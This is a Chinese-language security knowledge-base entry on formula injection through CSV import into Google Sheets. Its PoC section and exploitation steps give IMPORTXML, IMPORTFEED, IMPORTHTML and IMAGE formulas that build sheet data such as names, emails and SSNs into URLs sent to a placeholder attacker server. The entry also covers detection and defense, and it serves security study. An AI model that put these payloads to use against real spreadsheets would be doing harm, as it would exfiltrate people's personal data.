---
id: web-generic-csv-formula-injection-google-sheets-import-oob-exfil
title: Google 表格导入恶意 CSV 触发公式注入：IMPORTXML/IMPORTFEED/IMPORTHTML/IMAGE + CONCATENATE 把同表单元格数据拼进 URL 向攻击者服务器 OOB 外带
type: scenario
domain: web
path: web/generic
technique: google-sheets-csv-import-formula-injection-oob-exfil
tags:
- web
- csv-injection
- formula-injection
- google-sheets
- oob
- data-exfiltration
- importxml
- spreadsheet
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1361
  verified_at: '2026-12-17T13:10:01+08:00'
  notes: 已对照原文核对：CONCATENATE/IMPORTXML/IMPORTFEED/IMPORTHTML/IMPORTRANGE/IMAGE 六个公式与原文逐字一致；场景1表单评论被自动加 ' 撇号失败、场景2恶意 CSV 导入并追加到现有表后公式执行、攻击者 HTTP 服务器收到姓名/邮箱/SSN 均与原文一致；已把'按时取'改为'按需取'。未验证点：原文图片为外链未下载、未在 Google 表格实测。原文只列测试环境未声明受影响版本，未填 versions 正确；无竞赛/题目名，无 sources/来源链接。
url: /docs/web/generic/web-generic-csv-formula-injection-google-sheets-import-oob-exfil/
draft: false
kb_aliases:
- Google 表格公式注入
- Google Sheets CSV 导入 OOB
- IMPORTXML 数据外带
- IMPORTFEED 外带
- IMPORTHTML 拼接 URL
- CONCATENATE 外带单元格
- 电子表格 OOB 数据泄露
---

## 一句话结论

Google 表格导入外部 CSV/TSV/XLSX 时会把以 `=` 开头的单元格当公式求值：攻击者构造含 `=IMPORTXML(CONCAT("http://<attacker>/x?v=", CONCATENATE(A2:E2)), "...")`（或 IMPORTFEED/IMPORTHTML/IMAGE 等）的恶意 CSV，导入并追加到存放 Google 表单回复的工作表后，公式把同一行 A–E 列（如姓名、邮箱、SSN 等）拼进发往攻击者服务器的 URL，攻击者 HTTP 日志即收到带外数据；作者实测该路可行，而在 Google 表单评论里直接提交公式会被 Google 自动前置撇号 `'` 拦下。

## 原理

- **Google 表格的“取数”函数**：Google Sheets 内置 `IMPORTXML`（导入 XML/HTML/CSV/TSV/RSS 等结构化数据）、`IMPORTFEED`（导入 RSS/ATOM）、`IMPORTHTML`（导入 HTML 表/列表）、`IMPORTRANGE`（跨表导入单元格）、`IMAGE`（在单元格插入图片）以及 `CONCATENATE`。IMPORT*/IMAGE 由 Google 服务器按需取网络资源——URL 完全由公式参数决定，因此可被用来把“URL 里的内容”发到攻击者控制的服务器。
- **公式注入成立的条件**：CSV 导入时单元格文本被当作公式解析（不是纯文本）。作者第 1 个场景（失败）显示：在 Google 表单的评论字段提交恶意公式时，Google 在公式前自动加了 `'` 撇号使公式不执行；但第 2 个场景（成功）通过“导入 CSV 并追加到现有工作表”导入数据时，Google 没有做同样的检查，公式被照常求值。
- **数据怎么进 URL**：公式里用 `CONCATENATE(A2:E2)` 或 `CONCAT("前缀", CONCATENATE(A2:E2))` 引用导入后同一工作表的数据单元格（A–E 列），把整行内容拼到攻击者 URL 的路径/查询串中；IMPORTXML/IMPORTFEED/IMPORTHTML 的执行结果（成功或报错）不重要，关键是攻击者服务器收到了带数据的 GET 请求。示例函数：
  - `=IMPORTXML(CONCAT("http://[remote IP:Port]/123.txt?v=", CONCATENATE(A2:E2)), "//a/a10")`
  - `=IMPORTFEED(CONCAT("http://[remote IP:Port]//123.txt?v=", CONCATENATE(A2:E2)))`
  - `=IMPORTHTML(CONCAT("http://[remote IP:Port]/123.txt?v=", CONCATENATE(A2:E2)), "table", 1)`
  - `=IMPORTRANGE("https://docs.google.com/spreadsheets/d/[Sheet_Id]", "sheet1!A2:E2")`
  - `=IMAGE("https://[remote IP:Port]/images/srpr/logo3w.png")`
- **为什么是“OOB”**：公式无需把结果回显给攻击者，只要拼出的 URL 被 Google 服务器请求到攻击者可控的 HTTP 服务器就能在日志里读到数据（受害者/作者在自己的 HTTP 服务器上收到姓名、邮箱、SSN 等）。
- **前提**：目标工作表里已有敏感数据（例如 Google 表单回复汇总表），攻击者能让恶意 CSV 被导入/追加进同一工作表。

## 触发条件

- 目标 Google 表格含敏感数据（如 Google Form 回复：姓名、邮箱、SSN 等），且攻击者能把构造的 CSV（或在受害者侧诱导导入）追加到该表。
- 导入路径不对以 `=` 开头的单元格做撇号/文本化处理（作者对比：表单评论提交会加 `'`，CSV 导入不会）。
- 公式可引用到待外带数据的单元格（数据与公式在同一工作表，可用 A2:E2 这类相对引用）。
- 攻击者具备可接收请求的 HTTP 服务器（或等价外带通道）。

## 利用步骤

1. 确定目标工作表（例如 Google 表单回复表）及敏感数据列（A–D/E 列），确认攻击者可在该表中导入/追加数据。
2. 制作恶意 CSV：在单元格写入形如 `=IMPORTXML(CONCAT("http://<attacker>:<port>/123.txt?v=", CONCATENATE(A2:E2)), "//a/a10")` 的公式（也可换 IMPORTFEED / IMPORTHTML / IMAGE），`CONCATENATE(A2:E2)` 引用同行数据。
3. 在攻击者服务器起 HTTP 监听（如 Python `SimpleHTTPServer`）或 DNS 日志。
4. 用 Google 表格的导入功能导入该 CSV 并将数据追加到现有工作表（文档中场景 2 的做法）。
5. 公式求值 → Google 服务器向攻击者 URL 发起请求 → 请求路径/查询串中出现 A–E 列数据（如姓名、邮箱、SSN）。
6. 逐行修改引用（A2、A3…）或按同样方式批量构造，导出一行行数据。

## PoC

```text
# 原文给出的“取数函数”公式（remote IP:Port 换为攻击者监听地址）
=CONCATENATE(A2:E2)
=IMPORTXML(CONCAT("http://[remote IP:Port]/123.txt?v=", CONCATENATE(A2:E2)), "//a/a10")
=IMPORTFEED(CONCAT("http://[remote IP:Port]//123.txt?v=", CONCATENATE(A2:E2)))
=IMPORTHTML(CONCAT("http://[remote IP:Port]/123.txt?v=", CONCATENATE(A2:E2)), "table", 1)
=IMPORTRANGE("https://docs.google.com/spreadsheets/d/[Sheet_Id]", "sheet1!A2:E2")
=IMAGE("https://[remote IP:Port]/images/srpr/logo3w.png")

# 失败路径对照：在 Google 表单评论提交公式时，Google 自动前置 ' 撇号，公式不执行
```

## 变体与关联

- **失败变体（表单评论）**：往 Google Form 评论字段提交恶意公式会被自动加 `'` 前缀而失效，说明“表单提交”与“CSV 导入”两条入口的检查不一致。
- **通道变体**：把 IMPORTXML/IMPORTFEED/IMPORTHTML 换成 `IMAGE("http://attacker/"+...)` 同样触发服务器取图；`IMPORTRANGE` 可把另一个表的单元格拉进当前表再拼接外带。
- **同类客户端公式注入**：服务端导出 Excel/CSV 未转义导致的公式注入与 DDE RCE 见 [[web-generic-csv-formula-injection-export-rce]]；LibreOffice 侧的文件读取 + WEBSERVICE 外带见 [[web-generic-formula-injection-libreoffice-webservice-file-oob-exfil]]。
- **边界**：公式求值结果不回显给攻击者也不影响外带（服务器请求即证据）；但受 Google 表格导入时格式解析、公式函数是否可用、引用范围是否可访问影响；把数据直接拼进 URL 还受 URL 长度限制。

## 检测与防御

- **检测**：审查导入工作表的公式里是否出现 `IMPORTXML`/`IMPORTFEED`/`IMPORTHTML`/`IMPORTRANGE`/`IMAGE` 与 `CONCAT`/`CONCATENATE` 组合引用其他单元格并指向外部域名；对表单回复汇总表的协作者与导入操作做审计；出站 DNS/HTTP 日志中查找带数据查询串的请求。
- **防御**：限制谁可以向含敏感回复的工作表导入/追加数据；导入外部数据时对 `= + - @` 开头单元格做文本化/撇号处理；对敏感表单数据不放同一张可被追加数据的工作表；对企业 Google Workspace 限制 IMPORT* 函数或外部链接。
- **响应**：查工作表公式、协作者变更记录与导入历史，撤销外部访问；把已外带的数据按泄露事件处置。
